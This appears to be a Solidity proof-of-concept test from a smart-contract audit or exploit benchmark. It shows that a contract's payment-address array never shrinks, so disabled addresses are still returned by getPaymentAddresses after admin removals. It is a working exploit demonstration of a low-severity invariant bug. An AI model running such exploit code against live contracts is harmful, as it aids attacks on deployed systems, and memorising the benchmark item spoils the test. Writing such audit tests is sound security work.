// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L02b1b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Root cause: paymentAddressesMp[PAYMENT_KEY] is append-only.
        // addPaymentAddress pushes; removePaymentAddress only flips the
        // enable mapping and never shrinks the array.
        uint256 n = 10;
        address[] memory addrs = new address[](n);
        for (uint256 i = 0; i < n; i++) {
            addrs[i] = address(uint160(0x2000 + i));
            blueprint.addPaymentAddress(addrs[i]);
        }

        // Disable all but the last two.
        for (uint256 i = 0; i < n - 2; i++) {
            blueprint.removePaymentAddress(addrs[i]);
        }

        address[] memory list = blueprint.getPaymentAddresses();

        // getPaymentAddresses returns the FULL append-only array, including
        // entries that were disabled via removePaymentAddress.
        assertEq(list.length, n, "array shrank after removal");
        assertEq(list[0], addrs[0], "disabled address not returned");
        assertFalse(blueprint.paymentAddressEnableMp(addrs[0]), "address should be disabled");

        // Record the broken invariant: enumeration is monotonic and unbounded.
        _impact("broken_invariant", 1);
        _impact("array_len", list.length);
    }
}
